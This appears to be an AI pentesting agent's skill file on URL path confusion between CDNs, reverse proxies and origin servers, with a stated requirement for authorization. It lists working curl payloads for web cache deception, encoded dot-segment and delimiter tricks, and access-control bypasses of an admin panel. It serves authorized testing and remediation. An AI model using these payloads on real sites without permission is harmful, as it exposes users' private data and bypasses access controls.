---
name: path-confusion
description: "Detect and exploit URL path confusion between origin servers, caches, and reverse proxies to achieve web cache deception, access control bypass, and content injection."
---

## When to use

Use when the target sits behind a CDN, reverse proxy, or caching layer that may interpret URL paths differently from the origin server.
Apply when path normalization, dot-segment resolution, or static file extension matching differs between layers.
Use for web cache deception, access control bypass, and path traversal via normalization differentials.
Do not test against shared production caches without explicit authorization for cache-affecting tests.

## Inputs

- Authorization record with explicit permission for cache-affecting tests.
- Architecture knowledge: CDN/cache vendor, reverse proxy, origin server/framework.
- Baseline responses for authenticated and unauthenticated requests.
- Known caching rules (file extensions, paths, Cache-Control headers).
- Two owned accounts for cross-user cache deception testing.

## Recording Proxy

All HTTP requests during testing MUST go through the recording proxy for L3 evidence capture:

```bash
curl -sS --proxy http://127.0.0.1:8788 \
  --cacert /app/data/traffic/_ca/mitmproxy-ca-cert.pem \
  -w "\nHTTP_STATUS:%{http_code} SIZE:%{size_download}\n" \
  "https://TARGET/api/endpoint"
```

## Background

Path confusion exploits discrepancies in how different HTTP layers parse URL paths.
When a cache/CDN and an origin server disagree on what a URL means, an attacker can:
- **Cache deception:** Trick the cache into storing a victim's private response under a URL the attacker controls
- **Access control bypass:** Reach protected resources by confusing path-based routing rules
- **Content injection:** Serve attacker-controlled content from cached responses

Research: PortSwigger BlackHat USA 2024, "Gotta Cache 'em all"
OWASP WSTG latest: Test for Path Confusion (4.2.13)

## Procedure

### Phase 1: Identify the Architecture

1. **Fingerprint the cache/CDN.** Check response headers for `X-Cache`, `CF-Cache-Status`, `X-Varnish`, `Age`, `Via`, `X-CDN`, `X-Served-By`.
2. **Fingerprint the origin.** Check `Server`, `X-Powered-By`, framework-specific headers.
3. **Map caching rules.** Request URLs with static extensions (.js, .css, .png, .svg, .woff2) and check if `X-Cache: HIT` appears on second request.

```bash
# Check if caching is active
curl -sS --proxy http://127.0.0.1:8788 \
  --cacert /app/data/traffic/_ca/mitmproxy-ca-cert.pem \
  -D- "https://TARGET/static/app.js" | grep -i "x-cache\|cf-cache\|age\|via"

# Repeat to confirm cache hit
curl -sS --proxy http://127.0.0.1:8788 \
  --cacert /app/data/traffic/_ca/mitmproxy-ca-cert.pem \
  -D- "https://TARGET/static/app.js" | grep -i "x-cache\|cf-cache\|age"
```

### Phase 2: Path Mapping Confusion

Test whether appending a static extension to a dynamic URL tricks the cache into storing it:

```bash
# Original dynamic endpoint (not cached)
curl -sS -D- "https://TARGET/my-account"
# → X-Cache: MISS, Cache-Control: no-store

# Append path with static extension
curl -sS -D- "https://TARGET/my-account/anything.js"
# If origin still serves /my-account content but cache sees .js → CACHEABLE
# Second request from unauthenticated session should return cached private data

# Variations:
/my-account/x.css
/my-account/x.png
/my-account/x.svg
/my-account/.js
/my-account/;.js        # Semicolon path parameter
/my-account%2F.js       # Encoded slash
```

### Phase 3: Normalization Confusion

Test encoded dot-segments that the origin resolves but the cache doesn't:

```bash
# Encoded dot-segment traversal
curl -sS -D- "https://TARGET/static/..%2fmy-account"
# Cache sees: /static/..%2fmy-account (looks like /static/ → cacheable)
# Origin sees: /my-account (resolved dot-segment → serves private data)

# Double encoding
curl -sS -D- "https://TARGET/static/..%252f..%252fmy-account"

# Backslash (IIS/Windows)
curl -sS -D- "https://TARGET/static/..%5cmy-account"

# Mixed case dot-segments
curl -sS -D- "https://TARGET/static/..%2F/my-account"
```

### Phase 4: Delimiter Confusion

Test path delimiters that one layer recognizes but another doesn't:

```bash
# Semicolon (Java/Spring path parameters)
curl -sS -D- "https://TARGET/my-account;.js"
# Origin: /my-account (strips ;.js as path parameter)
# Cache: /my-account;.js (sees .js extension → cacheable)

# Hash/fragment (shouldn't reach server, but some proxies forward it)
curl -sS -D- "https://TARGET/my-account%23.js"

# Null byte
curl -sS -D- "https://TARGET/my-account%00.js"

# Question mark encoding
curl -sS -D- "https://TARGET/my-account%3f.js"
```

### Phase 5: Web Cache Deception Exploitation

```
Attack flow:
1. Attacker crafts URL: https://target.com/my-account/exploit.css
2. Attacker sends this URL to victim (phishing, link injection, etc.)
3. Victim clicks → origin serves /my-account with private data
4. Cache stores response under /my-account/exploit.css (caches as CSS)
5. Attacker requests https://target.com/my-account/exploit.css
6. Cache serves victim's private data to attacker
```

```bash
# Step 1: Send cache-deception URL while authenticated as victim
curl -sS -b "session=VICTIM_SESSION" \
  "https://TARGET/my-account/exploit.css" -D- \
  | grep -i "x-cache\|cache-control"

# Step 2: Request same URL unauthenticated
curl -sS "https://TARGET/my-account/exploit.css"
# If this returns victim's private data → Web Cache Deception confirmed
```

### Phase 6: Access Control Bypass via Path Confusion

```bash
# Admin panel blocked by proxy rules on /admin
curl -sS "https://TARGET/admin" → 403

# Try normalization bypass
curl -sS "https://TARGET/static/../admin"
curl -sS "https://TARGET/admin%2f"
curl -sS "https://TARGET/%61dmin"      # URL-encoded 'a'
curl -sS "https://TARGET/admin;.js"
curl -sS "https://TARGET/Admin"        # Case variation
curl -sS "https://TARGET/admin."       # Trailing dot
curl -sS "https://TARGET//admin"       # Double slash
curl -sS "https://TARGET/./admin"      # Dot-segment
curl -sS "https://TARGET/admin%20"     # Trailing space
curl -sS "https://TARGET/admin%09"     # Trailing tab
```

## Confusion Matrix

| Origin behavior | Cache behavior | Result |
|---|---|---|
| Resolves `/a/..%2fb` → `/b` | Keeps literal `..%2f` | Cache stores /b content under /a path |
| Strips `;params` from path | Keeps `;params` in cache key | Cache deception via path params |
| Ignores trailing `.js` | Caches based on `.js` extension | Cache deception via extension |
| Case-insensitive routing | Case-sensitive cache keys | ACL bypass via case variation |
| Treats `%2f` as `/` | Treats `%2f` as literal | Path traversal through proxy |

## Stack-Specific Behaviors

| Stack | Normalization behavior |
|---|---|
| Nginx | Decodes `%2f` → `/` by default; merges `//` |
| Apache | Does NOT decode `%2f` by default; `AllowEncodedSlashes` controls this |
| IIS/ASP.NET | Decodes `%2f`, resolves backslash `\` as path separator |
| Spring/Tomcat | Strips `;params` (path parameters), resolves dot-segments |
| Express/Node | Does NOT resolve dot-segments by default |
| Django | Appends trailing `/` (APPEND_SLASH), case-sensitive |
| Cloudflare | Normalizes before caching; strips some encoded chars |
| Varnish | Uses raw URL as cache key by default |
| Fastly | Configurable normalization; default keeps encoded chars |

## Severity Assessment

| Finding | Severity |
|---|---|
| Web cache deception → private data exposure | High-Critical |
| Path confusion → admin panel access | Critical |
| Path confusion → API ACL bypass | High |
| Normalization differential detected, no exploitable impact | Informational |

## Evidence Requirements

- Architecture identification (cache vendor, origin framework).
- Baseline cached vs uncached response comparison.
- The specific path confusion payload and what each layer interprets it as.
- For cache deception: proof that unauthenticated request returns victim's private data.
- For ACL bypass: proof that blocked resource is accessible via confused path.
- Negative control: original path behaves as expected.
- Confirmation that no shared cache was poisoned for real users.

## Outputs and Hand-off

Hand off every confirmed finding to [triage-validation](../../triage-validation/SKILL.md).
Include the exact path confusion payload, architecture details, and cache behavior.
Recommend: normalize URLs consistently at the edge, use `Cache-Control: no-store` for dynamic content, validate paths at the origin regardless of proxy rules.

## References

- PortSwigger Research, "Gotta Cache 'em all" (BlackHat USA 2024)
- PortSwigger Web Security Academy: Web Cache Deception
- OWASP WSTG latest: 4.2.13 Test for Path Confusion
- Orange Tsai, "A New Era of SSRF" (path confusion origins)
- Cloudflare, "Understanding Web Cache Deception"
